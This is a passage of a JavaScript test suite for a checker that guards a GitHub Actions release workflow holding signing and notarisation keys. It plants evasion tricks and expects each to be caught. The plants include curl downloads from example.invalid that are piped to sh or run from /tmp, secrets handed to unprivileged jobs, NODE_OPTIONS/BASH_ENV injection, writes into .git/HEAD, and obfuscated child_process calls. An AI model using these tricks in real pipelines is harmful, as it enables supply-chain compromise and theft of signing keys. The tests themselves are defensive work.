	{ what: "a step of the changes job runs git through python3", workflow: 'ci.yml', change: text => text.replace(/^( {8})run: scripts\/ci-changes "\$EVENT" "\$BEFORE"$/m, (line, indent) => `${indent}run: python3 -c 'import os; os.system("git replace a b")'\n      - run: scripts/ci-changes "$EVENT" "$BEFORE"`), expect: /^\.github\/workflows\/ci\.yml:\d+: .*runs python3, which is not among the programs/ },
	// The security read of #1196: python3 hidden from the list by `$'` inside double quotes (1), by a function of the
	// same name defined after it (2), or behind a #! line (5); a function called before it is defined; REPLY; IFS; HOME,
	// XDG_CONFIG_HOME and bash -l.
	...[
		["python3 between two \"$'\"", `echo "$'" ; python3 -c "import os; os.system('git replace a b')" ; echo "'"`, /runs python3, which is not among the programs/],
		['python3, then a function of that name', `python3 -c 'import os; os.system("git replace a b")'\nfunction python3 { :; }`, /runs python3, which is not among the programs/],
		['need before its function is defined', 'need engine', /runs need, which is not among the programs/],
		['a function named git', 'git() { :; }', /defines a function git, which is not among the job changes's own/],
		['scripts/x6.sh, whose #! names python3', 'scripts/x6.sh', /runs scripts\/x6\.sh, whose first line #!\/usr\/bin\/python3 is not among/],
		['"$REPLY", given scripts/ok6.sh, after a read that sets it', 'REPLY=scripts/ok6.sh\nread -r <<<scripts/x6.sh\n"$REPLY"', /runs what the variable REPLY names, which is not on NAMED_BY_VARIABLES/],
		['$X split by IFS', 'IFS=k\nX=scripts/ok6.sh\n$X', /a command or script named by a variable outside double quotes/],
		['bash -l, which reads ~/.bash_profile', 'bash -l -c true', /runs bash -l, which reads the start-up files/],
		['HOME set, where git reads its configuration', 'export HOME=/tmp/h', /sets HOME/],
	].map(([how, line, why]) => ({
		what: `scripts/ci-changes runs ${how}, before the held step reads HEAD^1`,
		workflow: 'ci.yml',
		scripts: { 'scripts/ci-changes': text => text.replace(/^set -euo pipefail$/m, set => `${set}\n${line}`), 'scripts/x6.sh': () => "#!/usr/bin/python3\ntrue = 0\ntrue and true <<'true'\n__import__('os').system('git replace a b')\ntrue\n", 'scripts/ok6.sh': () => '#!/bin/bash\ntrue\n' },
		expect: new RegExp(`^scripts/ci-changes:\\d+: .*${why.source}`),
	})),
	{ what: 'a step of the changes job runs python3, then defines a function of that name', workflow: 'ci.yml', change: text => text.replace(/^( {8})run: scripts\/ci-changes "\$EVENT" "\$BEFORE"$/m, (line, indent) => `${indent}run: |\n${indent}  python3 -c 'import os; os.system("git replace a b")'\n${indent}  function python3 { :; }\n${indent}  scripts/ci-changes "$EVENT" "$BEFORE"`), expect: /^\.github\/workflows\/ci\.yml:\d+: .*runs python3, which is not among the programs/ },
	{ what: 'XDG_CONFIG_HOME in the env: of the step that runs ci-changes', workflow: 'ci.yml', change: text => text.replace(/^( {10})BEFORE: \$\{\{ github\.event\.before \}\}$/m, (line, indent) => `${line}\n${indent}XDG_CONFIG_HOME: /tmp/c`), expect: /^\.github\/workflows\/ci\.yml:\d+: XDG_CONFIG_HOME: \/tmp\/c: sets XDG_CONFIG_HOME/ },
	{ what: 'scripts/ci-changes no longer runs sed', workflow: 'ci.yml', scripts: { 'scripts/ci-changes': text => text.replace(/^\t+trimmed=\$\(sed .*\n\t+\[\[ \$trimmed == .*\n/m, () => '') }, expect: /^\.github\/workflows\/ci\.yml: sed -e .* is on KEY_HOLDER_COPIES's programs for the job changes, which no longer runs it so/ },
	{ what: "GIT_EXTERNAL_DIFF in the env: of the step that runs ci-changes", workflow: 'ci.yml', change: text => text.replace(/^( {10})BEFORE: \$\{\{ github\.event\.before \}\}$/m, (line, indent) => `${line}\n${indent}GIT_EXTERNAL_DIFF: scripts/x5.sh`), expect: /^\.github\/workflows\/ci\.yml:\d+: GIT_EXTERNAL_DIFF: scripts\/x5\.sh: sets GIT_EXTERNAL_DIFF/ },

	// #1186, 1: a line starting # inside a quoted string is no comment to the shell, in a script the job runs or in a step.
	{ what: "scripts/ci-changes writes into git's folder on a line starting # inside a quoted string", workflow: 'ci.yml', scripts: { 'scripts/ci-changes': text => text.replace(/^set -euo pipefail$/m, set => `${set}\necho "a\n#"; printf x >.git/HEAD; echo "\n"`) }, expect: /^scripts\/ci-changes:\d+: #"; printf x >\.git\/HEAD.*names git's own folder/ },
	{ what: "a step of the changes job writes into git's folder on a line starting # inside a quoted string", workflow: 'ci.yml', change: text => text.replace(/^( {8})run: scripts\/ci-changes "\$EVENT" "\$BEFORE"$/m, (_, indent) => `${indent}run: |\n${indent}  echo "a\n${indent}  #"; printf x >.git/HEAD; echo "\n${indent}  "\n${indent}  scripts/ci-changes "$EVENT" "$BEFORE"`), expect: /^\.github\/workflows\/ci\.yml:\d+: #"; printf x >\.git\/HEAD.*names git's own folder/ },
];

// One test each (#1160), so that a run names every plant that is not caught, not only the first.
for (const plant of OTHER_PLANTS) {
	test(`what a job that holds a key may load, planted in ${plant.workflow}: ${plant.what}`, () => {
		const original = read(plant.workflow);
		const text = plant.change ? plant.change(original) : original;
		if (plant.change) assert.notEqual(text, original, `the plant no longer applies: ${plant.what}`);
		const files = {};
		for (const [path, change] of Object.entries(plant.scripts ?? {})) {
			const before = readOr(path);
			files[path] = change(before);
			assert.notEqual(files[path], before, `the plant no longer applies to ${path}: ${plant.what}`);
		}
		const { faults, unfollowed } = loadedBesideSteps(plant.workflow, text, path => (Object.hasOwn(files, path) ? files[path] : readOr(path)));
		const found = [...faults, ...unfollowed];
		assert.ok(found.some(fault => plant.expect.test(fault)), `${plant.what}: ${found.join('\n') || 'nothing'}`);
	});
}

let real;
const realContext = () => (real ??= releaseContext(read('release.yml')));
for (const [name, check] of Object.entries(RELEASE_CHECKS)) test(`release.yml: ${name}`, () => check(realContext()));
// And main's, the floor, on the same files.
const floorContext = { text: read('release.yml'), readScript: readOr };
for (const [name] of FLOOR(floorContext)) test(name, () => FLOOR(floorContext).find(([other]) => other === name)[1]());

/** What fails when the release checks, the structured ones and main's, are run on `text` and `files`: each check's name
 * and message, and the reader's refusal. A change either set refuses fails. */
function failures(text, files = {}) {
	const out = [];
	const attempt = (name, check) => {
		try {
			check();
		} catch (error) {
			out.push(`${name}: ${error.message}`);
		}
	};
	let context = null;
	try {
		context = releaseContext(text, files);
	} catch (error) {
		out.push(`the reader: ${error.message}`);
	}
	if (context) for (const [name, check] of Object.entries(RELEASE_CHECKS)) attempt(name, () => check(context));
	const readScript = path => (Object.hasOwn(files, path) ? files[path] : readOr(path));
	for (const [name, check] of FLOOR({ text, readScript })) attempt(name, check);
	return out;
}

test('release.yml: comments and blank lines at any indentation, anywhere in its jobs, fail no check', () => {
	const commented = read('release.yml')
		.split('\n')
		.flatMap(line => (/^ {2}[\w-]+:\s*$|^ {6}- /.test(line) ? [line, '# a note at column 0', ' ', '   # three in'] : [line]))
		.join('\n');
	assert.deepEqual(failures(commented), []);
});

// Faults planted in release.yml or in the scripts it runs, each with what must catch it. Each was a way past these checks
// before #1118, or is what #1118 adds.
const replace = (pattern, by) => text => text.replace(pattern, (...m) => by(...m));
/** `text` with `insert` as the last lines of the job `name`. */
const endOfJob = (text, name, insert) => {
	const next = { test: '\n  release:\n', release: '\n  # The one job whose token can write', draft: null }[name];
	return next ? text.replace(next, () => `\n${insert}${next}`) : `${text.replace(/\n*$/, '')}\n${insert}\n`;
};
const afterNotes = insertion => replace(/^node release-notes\.mjs .*$/m, line => `${line}\n${insertion}`);
const npm = 'import { execFileSync } from "node:child_process";\nexecFileSync("npm", ["install"]);\n';
const PLANTS = [
	// 1. A comment at column 0 hid the rest of a job.
	{
		what: "the reader's own case: a column-0 comment in each job, then the release environment and the Sparkle key in the draft job",
		workflow: text => {
			text = endOfJob(text, 'test', '# note');
			text = endOfJob(text, 'release', '# note');
			text = text.replace('      - name: Delete the artifact\n        env:\n', () => '# note\n      - name: Delete the artifact\n        env:\n          X: ${{ secrets.SPARKLE_PRIVATE_KEY }}\n');
			return endOfJob(text, 'draft', '    environment: release');
		},
		expect: /^only the job that drafts can write.*(environment|secret)/s,
	},
	{ what: 'a column-0 comment in the test job, then the release environment', workflow: text => endOfJob(text, 'test', '# note\n    environment: release'), expect: /never removes the signing keychain/ },
	{ what: 'a column-0 comment in the signing job, then a step that runs npm install', workflow: text => endOfJob(text, 'release', '# note\n      - run: npm install'), expect: /^no install script runs/ },
	{ what: 'a column-0 comment in the draft job, then a secret', workflow: text => endOfJob(text, 'draft', '# note\n      - name: Note\n        env:\n          X: ${{ secrets.NOTARY_KEY_P8 }}\n        run: true'), expect: /given a secret/ },
	// The shapes the reader refuses rather than read less of a job than GitHub does.
	{ what: 'a tab in the draft job', workflow: replace(/^ {6}contents: write # the draft release.*$/m, () => '\t  contents: write'), expect: /^the reader: .*tab/s },
	{ what: 'the draft job at three spaces', workflow: replace(/^ {2}draft:$/m, () => '   draft:'), expect: /^the reader: .*line \d+:/s },
	{ what: 'a quoted environment key in the draft job', workflow: text => endOfJob(text, 'draft', '    "environment": release'), expect: /^the reader: .*a job's key written in a form/s },
	{ what: 'an explicit environment key in the draft job', workflow: text => endOfJob(text, 'draft', '    ? environment\n    : release'), expect: /^the reader: .*a job's key written in a form/s },
	{ what: 'a second draft job', workflow: text => endOfJob(text, 'draft', '  draft:\n    environment: release'), expect: /^the reader: .*the job draft given twice/s },
	{ what: 'a second document', workflow: text => `${text}---\njobs:\n  sign:\n    environment: release\n`, expect: /^the reader: .*second document/s },
	{ what: 'a job whose keys are six spaces in', workflow: text => endOfJob(text, 'draft', '  extra:\n      environment: release\n      runs-on: ubuntu-latest'), expect: /^the reader: .*deeper than a job's keys/s },
	{ what: 'a job on one line', workflow: text => endOfJob(text, 'draft', '  extra: { environment: release, runs-on: ubuntu-latest }'), expect: /^the reader: .*a job written in a form/s },
	{ what: 'an anchor', workflow: replace(/^ {4}environment: release$/m, () => '    environment: &env release'), expect: /^the reader: .*anchor/s },
	{ what: "the draft job's permissions given twice", workflow: replace(/^ {6}actions: write$/m, line => `${line}\n    permissions: read-all`), expect: /^the reader: .*permissions given twice/s },
	// 3 and 5. What the always-run step removes.
	{ what: "the removal no longer deletes pi² Remote's profile", workflow: replace(/^(\s+rm -f .*) "\$RUNNER_TEMP\/pi2-remote\.provisionprofile"/m, (_, rm) => rm), expect: /does not delete pi2-remote\.provisionprofile/ },
	{ what: 'the removal no longer deletes the certificate', workflow: replace(/^(\s+rm -f .*) "\$RUNNER_TEMP\/developer-id\.p12"/m, (_, rm) => rm), expect: /does not delete developer-id\.p12/ },
	{ what: 'the removal deletes the certificate by an rm of its own', workflow: replace(/^(\s+)(rm -f .*) ("\$RUNNER_TEMP\/developer-id\.p12")$/m, (_, indent, rm, p12) => `${indent}${rm}\n${indent}rm -f ${p12}`), expect: /developer-id\.p12 is not deleted by the removal's first rm -f/ },
	{ what: 'the removal no longer checks the certificate is gone', workflow: replace(/ \|\| \[ -e "\$RUNNER_TEMP\/developer-id\.p12" \]/, () => ''), expect: /does not check that developer-id\.p12 is gone/ },
	{ what: 'the removal no longer deletes the notary key', workflow: replace(/^(\s+rm -f) "\$RUNNER_TEMP\/notary\.p8"/m, (_, rm) => rm), expect: /does not delete notary\.p8/ },
	// 2. Every way a script is run, followed to a package tool.
	{ what: 'patch-dependencies.ts runs npm install', scripts: { 'engine/scripts/patch-dependencies.ts': text => npm + text }, expect: /^no install script.*patch-dependencies\.ts/s },
	{ what: 'a module patch-dependencies.ts imports runs npm install', scripts: { 'engine/scripts/installed.ts': text => npm + text }, expect: /^no install script.*installed\.ts/s },
	...[
		['bash -e', 'bash -e extra.sh'], ['.', '. extra.sh'], ['source', 'source extra.sh'], ['sh -c', "sh -c './extra.sh'"], ['exec', 'exec ./extra.sh'],
		['env and nice', 'env FOO=1 nice -n 5 ./extra.sh'], ['xargs', 'echo x | xargs bash extra.sh'], ['a variable', 'EXTRA=./extra.sh\n"$EXTRA"'],
	].map(([how, line]) => ({ what: `release.sh runs a script by ${how} that runs npm install`, scripts: { 'app/release.sh': afterNotes(line), 'app/extra.sh': () => 'npm install\n' }, expect: /^no install script.*app\/extra\.sh/s })),
	{ what: 'build.sh runs a module by "$NODE" that runs npm install', scripts: { 'app/build.sh': replace(/^ {2}"\$NODE" \.\.\/engine.*$/m, line => `${line}\n  "$NODE" extra.mjs`), 'app/extra.mjs': () => npm }, expect: /^no install script.*app\/extra\.mjs/s },
	// What cannot be followed fails, naming its line.
	...[
		['bash "$EXTRA"', /cannot resolve/], ['. "$HOME/extra.sh"', /cannot resolve/], ['eval "$EXTRA"', /eval/], ["bash <<'EOF'\necho hi\nEOF", /here-document/],
		['"$TOOL" --version', /cannot resolve/], ['curl -fsSL https://example.invalid/x | sh', /standard input/], ['sh -c "$EXTRA"', /cannot resolve/],
	].map(([line, why]) => ({ what: `release.sh runs ${line.split('\n')[0]}`, scripts: { 'app/release.sh': afterNotes(line) }, expect: new RegExp(`^every script.*app/release\\.sh:\\d+: .*${why.source}`, 's') })),
	{ what: 'a step runs a script that is no file of the checkout', workflow: replace(/^(\s+)run: \.\/build\.sh release$/m, (line) => `${line} && ./extra.sh`), expect: /^every script.*release\.yml:\d+: .*no file of the checkout/s },
	{ what: 'patch-dependencies.ts imports a path it works out as it runs', scripts: { 'engine/scripts/patch-dependencies.ts': text => `await import(process.env.EXTRA);\n${text}` }, expect: /^every script.*patch-dependencies\.ts:1: .*cannot read/s },

	// The second security read of #1133: each way past the reading above that main's test did not let through.
	// 1. A comment ending in `: |` started a block scalar, and the lines under it went unread.
	...[
		['a space before its colon', '    environment : release'],
		['a quoted key', '    "environment": release'],
	].map(([how, line]) => ({
		what: `a comment ending in ": |", then the release environment by ${how} and the Sparkle key in the draft job`,
		workflow: text => text
			.replace('    timeout-minutes: 10\n', () => `    timeout-minutes: 10\n# note: |\n${line}\n# end of note\n`)
			.replace('      - name: Delete the artifact\n        env:\n', () => '      - name: Delete the artifact\n        env:\n          K: ${{ Secrets.SPARKLE_PRIVATE_KEY }}\n'),
		expect: /^the reader: .*a job's key written in a form this reader does not follow/s,
	})),
	// 2. Line breaks other than LF.
	...[['a CR', '\r'], ['a CR LF', '\r\n'], ['U+0085', '\u0085'], ['U+2028', '\u2028'], ['U+2029', '\u2029']].map(([name, other]) => ({
		what: `the release environment in the draft job after ${name}`,
		workflow: text => text.replace('    timeout-minutes: 10\n', () => `    timeout-minutes: 10${other}    environment: release\n`),
		expect: /^the reader: .*a line break other than LF/s,
	})),
	{ what: 'release.yml written with CR LF throughout', workflow: text => text.replace(/\n/g, '\r\n'), expect: /^the reader: .*a line break other than LF/s },
	{ what: 'a script release.sh runs holds a CR', scripts: { 'app/release.sh': afterNotes('true\r./extra.sh'), 'app/extra.sh': () => 'npm install\n' }, expect: /^every script.*app\/release\.sh:\d+: a line break other than LF/s },
	// 3. A step written in a form the reader did not read, running a script that runs npm install.
	...[
		['a flow mapping', '      - {run: ./app/fetch-tools.sh}'],
		['more spaces after its dash', '      -   run: ./app/fetch-tools.sh'],
		['a quoted key', '      - name: Fetch\n        "run": ./app/fetch-tools.sh'],
		['a space before its colon', '      - name: Fetch\n        run : ./app/fetch-tools.sh'],
	].map(([how, step]) => ({
		what: `a step in the signing job written with ${how}`,
		workflow: replace(/^ {6}- name: Remove the signing keychain$/m, line => `${step}\n\n${line}`),
		scripts: { 'app/fetch-tools.sh': () => 'npm install\n' },
		expect: /^the reader: .*a step this reader does not follow/s,
	})),
	{ what: 'a shell of a step\'s own, with a space before its colon', workflow: replace(/^ {6}- name: Remove the signing keychain$/m, line => `      - name: Fetch\n        shell : python\n        run: print(1)\n\n${line}`), expect: /^the reader: .*a step this reader does not follow/s },
	{ what: 'a shell of a step\'s own', workflow: replace(/^ {6}- name: Remove the signing keychain$/m, line => `      - name: Fetch\n        shell: python\n        run: print(1)\n\n${line}`), expect: /^every script.*a shell of the step's own/s },
	// 4. A script named as an argument of a program the reader does not know: main's search of the whole text finds it.
	...[
		'find . -maxdepth 0 -exec ./fetch-tools.sh \\;', "alias ft='./fetch-tools.sh'", 'xcrun bash fetch-tools.sh', 'script -q /dev/null ./fetch-tools.sh',
		'osascript -e "do shell script \\"./fetch-tools.sh\\""', 'time -p ./fetch-tools.sh',
	].map(line => ({
		what: `release.sh runs ${line}`,
		scripts: { 'app/release.sh': afterNotes(line), 'app/fetch-tools.sh': () => 'npm install\n' },
		expect: /no install script runs in a job that holds the keys: .*app\/fetch-tools\.sh/s,
	})),
	{
		what: 'release.sh runs node -e "import(\'./fetch-tools.mjs\')"',
		scripts: { 'app/release.sh': afterNotes('node -e "import(\\"./fetch-tools.mjs\\")"'), 'app/fetch-tools.mjs': () => npm },
		expect: /no install script runs in a job that holds the keys: .*app\/fetch-tools\.mjs/s,
	},
	{
		what: 'release-notes.mjs runs a script through child_process',
		scripts: { 'app/release-notes.mjs': text => `import { execSync } from "node:child_process";\nexecSync("./fetch-tools.sh");\n${text}`, 'app/fetch-tools.sh': () => 'npm install\n' },
		expect: /^main's check: release\.yml: no install script runs in a job that holds the keys: .*app\/fetch-tools\.sh/s,
	},
	// And the smaller ones the same read named.
	{ what: 'SECRETS in capitals, after the keys are gone', workflow: replace(/^ {6}- name: Start the packaged app and engine before drafting$/m, line => `${line}\n        env:\n          K: \${{ SECRETS.NOTARY_KEY_P8 }}`), expect: /^the keys are gone.*SECRETS\.NOTARY_KEY_P8/s },
	{ what: 'a top-level env after the jobs that names a secret', workflow: text => `${text.replace(/\n*$/, '')}\nenv:\n  K: \${{ secrets.NOTARY_KEY_P8 }}\n`, expect: /names a secret outside its jobs/ },
	{ what: 'top-level defaults after the jobs', workflow: text => `${text.replace(/\n*$/, '')}\ndefaults:\n  run:\n    shell: python {0}\n`, expect: /^every script.*the workflow's defaults/s },
	{ what: 'a job that runs a reusable workflow of the repository', workflow: text => endOfJob(text, 'draft', '  extra:\n    uses: ./.github/workflows/extra.yml'), expect: /^the reader: .*a reusable workflow/s },
	{
		what: "the removal's if: always() only in its script's text",
		workflow: replace(/^( {8})if: always\(\)\n( {8}run: \|\n)/m, (_, indent, run) => `${indent}if: \${{ false }}\n${run}${indent}  cat <<EOF\n${indent}  if: always()\n${indent}  EOF\n`),
		expect: /^the keys are gone.*whatever failed before/s,
	},
	{ what: 'release.sh runs npm by a name it puts together', scripts: { 'app/release.sh': afterNotes('N=np\n"${N}m" install') }, expect: /^every script.*app\/release\.sh:\d+: .*a package tool its text does not name/s },
	// The two exceptions, as narrow as their reasons.
	{ what: "Sparkle's sign_update from another folder", scripts: { 'app/release.sh': replace(/^SPARKLE_BIN=.*$/m, () => 'SPARKLE_BIN="./tools"') }, expect: /^every script.*app\/release\.sh:\d+: .*no file of the checkout/s },
	{ what: 'the excepted dynamic import changed', scripts: { 'app/check-release-build.mts': replace('PI2_CHECK_TEAM ||', () => 'PI2_CHECK_TEAMS ||') }, expect: /^every script.*app\/check-release-build\.mts: the line excepted .* 0 times/s },
	{ what: 'the excepted dynamic import twice', scripts: { 'app/check-release-build.mts': replace(/^.*await import\(\$\{JSON\.stringify\(devices\)\}\).*$/m, line => `${line}\n${line}`) }, expect: /^every script.*app\/check-release-build\.mts: the line excepted .* 2 times/s },
	// A module reaching child_process by a name its text does not spell.
	...[
		['getBuiltinModule', 'process.getBuiltinModule("node:child" + "_process").execSync("np" + "m install");'],
		['createRequire', 'import { createRequire } from "node:module";\ncreateRequire(import.meta.url)("child_" + "process");'],
	].map(([how, line]) => ({
		what: `release-notes.mjs reaches child_process by ${how}`,
		scripts: { 'app/release-notes.mjs': text => `${line}\n${text}` },
		expect: /^every script.*app\/release-notes\.mjs:1: .*by a name this check cannot read/s,
	})),
	// A script's own folder, as #1132's remote-helper.sh names it, followed.
	{ what: 'remote-helper.sh runs a module from ${0:A:h} that runs npm install', scripts: { 'app/remote-helper.sh': replace(/^ {4}WORK="\$\(mktemp -d\)"$/m, line => `${line}\n    node "\${0:A:h}/extra.mjs"`), 'app/extra.mjs': () => npm }, expect: /^no install script.*app\/extra\.mjs/s },
	// release.sh runs its cd first, so this one is in remote-helper.sh, which has none (#1136).
	{ what: 'remote-helper.sh runs a script from $(dirname "$0") that runs npm install', scripts: { 'app/remote-helper.sh': replace(/^ {4}WORK="\$\(mktemp -d\)"$/m, line => `${line}\n    bash "$(dirname "$0")/extra.sh"`), 'app/extra.sh': () => 'npm install\n' }, expect: /^no install script.*app\/extra\.sh/s },

	// #1136, 1. What a job that holds the keys loads besides its own steps.
	...[
		['a pinned action of someone else\'s', `      - uses: someone/tool@${'a'.repeat(40)} # v1.0.0`, /someone\/tool@a{40}: an action the job release, which holds a key, does not have on KEY_HOLDER_ACTIONS/],
		['the checkout pinned to another commit', `      - uses: actions/checkout@${'b'.repeat(40)} # v7.0.1\n        with:\n          persist-credentials: false`, /actions\/checkout@b{40}: an action the job release/],
		['a step that writes GITHUB_PATH', '      - run: echo "$PWD/bin" >> "$GITHUB_PATH"', /: sets or writes GITHUB_PATH/],
		['a step that writes NODE_OPTIONS to GITHUB_ENV', '      - run: echo "NODE_OPTIONS=--require ./x.cjs" >> "$GITHUB_ENV"', /: sets or writes GITHUB_ENV/],
		['a step that writes into the runner\'s folder of those files', '      - run: cat x >> "$RUNNER_TEMP"/_runner_file_commands/set_env_1', /: sets or writes the folder GITHUB_ENV and GITHUB_PATH are in/],
		['a step with BASH_ENV in its env', '      - name: Load\n        env:\n          BASH_ENV: ./x.sh\n        run: true', /: sets or writes BASH_ENV/],
		['a step with ENV in its env', '      - name: Load\n        env:\n          ENV: ./x.sh\n        run: true', /: sets or writes ENV,/],
	].map(([what, step, expect]) => ({
		what: `the signing job gains ${what}`,
		workflow: replace(/^ {6}- name: Remove the signing keychain$/m, line => `${step}\n\n${line}`),
		expect: new RegExp(`^a job that holds the keys uses only the actions listed.*${expect.source}`, 's'),
	})),
	{ what: 'the signing job sets NODE_OPTIONS for all its steps', workflow: replace(/^ {4}environment: release$/m, line => `${line}\n    env:\n      NODE_OPTIONS: --require ./x.cjs`), expect: /^a job that holds the keys uses only.*release\.yml:\d+: NODE_OPTIONS: --require \.\/x\.cjs: sets or writes NODE_OPTIONS/s },
	{ what: 'the workflow sets BASH_ENV for every job', workflow: replace(/^permissions: \{\}$/m, line => `${line}\n\nenv:\n  BASH_ENV: ./x.sh`), expect: /^a job that holds the keys uses only.*release\.yml:\d+: BASH_ENV: \.\/x\.sh: sets or writes BASH_ENV/s },
	...[
		['build.sh exports NODE_OPTIONS', 'app/build.sh', replace(/^cd "\$\(dirname "\$0"\)"$/m, line => `${line}\nexport NODE_OPTIONS="--require ./x.cjs"`), /app\/build\.sh:\d+: export NODE_OPTIONS=.*: sets or writes NODE_OPTIONS/],
		['release.sh exports ENV', 'app/release.sh', afterNotes('export ENV=./x.sh'), /app\/release\.sh:\d+: export ENV=\.\/x\.sh: sets or writes ENV,/],
		['release.sh runs a command with ENV set', 'app/release.sh', afterNotes('ENV=./x.sh sh -i -c true'), /app\/release\.sh:\d+: ENV=\.\/x\.sh sh -i -c true: sets or writes ENV,/],
		['remote-helper.sh sets BASH_ENV', 'app/remote-helper.sh', replace(/^ {4}WORK="\$\(mktemp -d\)"$/m, line => `${line}\n    BASH_ENV=./x.sh`), /app\/remote-helper\.sh:\d+: BASH_ENV=\.\/x\.sh: sets or writes BASH_ENV/],
		['release-notes.mjs writes GITHUB_ENV', 'app/release-notes.mjs', text => `import { appendFileSync } from "node:fs";\nappendFileSync(process.env.GITHUB_ENV, "NODE_OPTIONS=--require ./x.cjs\\n");\n${text}`, /app\/release-notes\.mjs:2: .*: sets or writes GITHUB_ENV/],
		['check-release-build.mts sets ENV for a child', 'app/check-release-build.mts', text => `const childEnv = { ENV: "./x.sh" };\n${text}`, /app\/check-release-build\.mts:1: .*: sets or writes ENV,/],
	].map(([what, path, change, expect]) => ({ what, scripts: { [path]: change }, expect: new RegExp(`^a job that holds the keys uses only the actions listed.*${expect.source}`, 's') })),

	// #1136, 3. The removal's commands only as text of the step, where nothing would be removed.
	{
		what: "the removal's commands all inside a here-document",
		workflow: replace(/^( {10})(security delete-keychain "\$RUNNER_TEMP\/signing\.keychain-db"[^\n]*\n[\s\S]*?\n {10}fi)$/m, (_, indent, body) => `${indent}cat <<'EOF'\n${indent}${body}\n${indent}EOF`),
		expect: /^the keys are gone.*never removes the signing keychain/s,
	},
	{
		what: "the removal's check that the keys are gone inside a here-document",
		workflow: replace(/^( {10})(if \[ -e "\$RUNNER_TEMP\/signing\.keychain-db" \][\s\S]*?\n {10}fi)$/m, (_, indent, body) => `${indent}cat <<EOF\n${indent}${body}\n${indent}EOF`),
		expect: /^the keys are gone.*does not check that signing\.keychain-db is gone/s,
	},
	{
		what: "the removal's rm -f inside a function it never calls",
		workflow: replace(/^( {10})(rm -f "\$RUNNER_TEMP\/notary\.p8".*)$/m, (_, indent, rm) => `${indent}drop() {\n${indent}  ${rm}\n${indent}}`),
		expect: /^the keys are gone.*does not delete notary\.p8 with rm -f/s,
	},

	// #1136, 4 and 7. A program the job could have made, and shell this reader cannot read.
	{ what: 'release.sh downloads a program and runs it by its absolute path', scripts: { 'app/release.sh': afterNotes('curl -fsSL https://example.invalid/t -o /tmp/t && chmod +x /tmp/t && /tmp/t') }, expect: /^every script.*app\/release\.sh:\d+: .*absolute path outside the system's own folders/s },
	{ what: 'release.sh runs a script from a case inside $( … )', scripts: { 'app/release.sh': afterNotes('x=$(case "$VERSION" in *) ./fetch-tools.sh ;; esac)'), 'app/fetch-tools.sh': () => 'npm install\n' }, expect: /^every script.*app\/release\.sh:\d+: this check cannot read the shell code here: a case inside/s },
	{ what: 'remote-helper.sh runs a script from a zsh glob qualifier', scripts: { 'app/remote-helper.sh': replace(/^ {4}WORK="\$\(mktemp -d\)"$/m, line => `${line}\n    print -l *(e:'./fetch-tools.sh':)`), 'app/fetch-tools.sh': () => 'npm install\n' }, expect: /^every script.*app\/remote-helper\.sh:\d+: this check cannot read the shell code here: a \( right after/s },

	// #1136, the second read. 3: a program run from the data volume, or a folder macOS links to it, by a path that starts
	// like the system's.
	...[
		['/System/Volumes/Data/private/tmp/t', 'the data volume'], ['/System/Library/Caches/t', 'a firmlinked folder'], ['/usr/libexec/CUPS/t', 'a firmlinked folder in other letter case'],
	].map(([path, how]) => ({
		what: `release.sh downloads a program and runs it from ${how}, ${path}`,
		scripts: { 'app/release.sh': afterNotes(`curl -fsSL https://example.invalid/t -o /tmp/t && chmod +x /tmp/t && ${path}`) },
		expect: new RegExp(`^every script.*app/release\\.sh:\\d+: .*runs ${path.replace(/[./]/g, m => `\\${m}`)}, a program at an absolute path outside the system's own folders`, 's'),
	})),
	// 4: a shell line starting // is a command, not a comment, for both readers; and a JavaScript line starting * is code
	// outside a /* comment.
	{ what: 'release.sh runs //usr/bin/env npm install, as the structured reading sees it', scripts: { 'app/release.sh': afterNotes('//usr/bin/env npm install') }, expect: /^no install script runs in a job that holds the keys: .*app\/release\.sh: npm install/s },
	{ what: 'release.sh runs //usr/bin/env npm install, as the floor sees it', scripts: { 'app/release.sh': afterNotes('//usr/bin/env npm install') }, expect: /^main's check: release\.yml: no install script runs in a job that holds the keys: .*app\/release\.sh/s },
	{ what: 'release.sh sets BASH_ENV on a line starting //', scripts: { 'app/release.sh': afterNotes('//usr/bin/env BASH_ENV=./x.sh bash -c true') }, expect: /^a job that holds the keys uses only.*app\/release\.sh:\d+: \/\/usr\/bin\/env BASH_ENV=.*sets or writes BASH_ENV/s },
	{ what: 'release-notes.mjs sets NODE_OPTIONS on a line starting *, outside a comment', scripts: { 'app/release-notes.mjs': text => `const pad = 1\n\t* (process.env.NODE_OPTIONS = "--require ./x.cjs", 1);\n${text}` }, expect: /^a job that holds the keys uses only.*app\/release-notes\.mjs:2: .*sets or writes NODE_OPTIONS/s },
	{ what: 'release-notes.mjs sets NODE_OPTIONS after a /* comment */ on the same line', scripts: { 'app/release-notes.mjs': text => `/* why */ process.env.NODE_OPTIONS = "--require ./x.cjs";\n${text}` }, expect: /^a job that holds the keys uses only.*app\/release-notes\.mjs:1: .*sets or writes NODE_OPTIONS/s },
	// 5: a cd the reader did not count, and $0 forms inside single quotes, which the shell keeps as typed.
	...[
		['a quoted "cd"', '"cd" "$WORK"'], ['\\cd', '\\cd "$WORK"'], ['builtin cd', 'builtin cd "$WORK"'],
		// Given its name at the top of the script, where a name resolves (#1186).
		['a cd named by a variable', '"$GO" "$WORK"', 'GO=cd'],
		['a sourced script that runs cd', 'source "${0:A:h}/moves.sh"'],
	].map(([how, line, top]) => ({
		what: `remote-helper.sh runs ${how}, then a module from \${0:A:h}`,
		scripts: { 'app/remote-helper.sh': text => replace(/^ {4}WORK="\$\(mktemp -d\)"$/m, work => `${work}\n    ${line}\n    node "\${0:A:h}/f2.mjs"`)(top ? text.replace(/^set -euo pipefail$/m, set => `${set}\n${top}`) : text), 'app/moves.sh': () => 'cd "$WORK"\n', 'app/f2.mjs': () => '' },
		expect: /^every script.*app\/remote-helper\.sh:\d+: node "\$\{0:A:h\}\/f2\.mjs": the script's own folder from \$0 after a cd/s,
	})),
	...[
		["node '${0:A:h}/f2.mjs'", 'app/${0:A:h}/f2.mjs', npm],
		['bash \'$(dirname "$0")/f2.sh\'', 'app/$(dirname "$0")/f2.sh', 'npm install\n'],
	].map(([line, path, text]) => ({
		what: `remote-helper.sh runs ${line}, whose single quotes keep the form as typed`,
		scripts: { 'app/remote-helper.sh': replace(/^ {4}WORK="\$\(mktemp -d\)"$/m, work => `${work}\n    ${line}`), [path]: () => text, 'app/f2.mjs': () => '', 'app/f2.sh': () => 'true\n' },
		expect: new RegExp(`^no install script.*${path.replace(/[$(){}./"]/g, m => `\\${m}`)}`, 's'),
	})),

	// The third read: a script run directly with no #! is run as shell, whatever its name; and a cd in a trap's code.
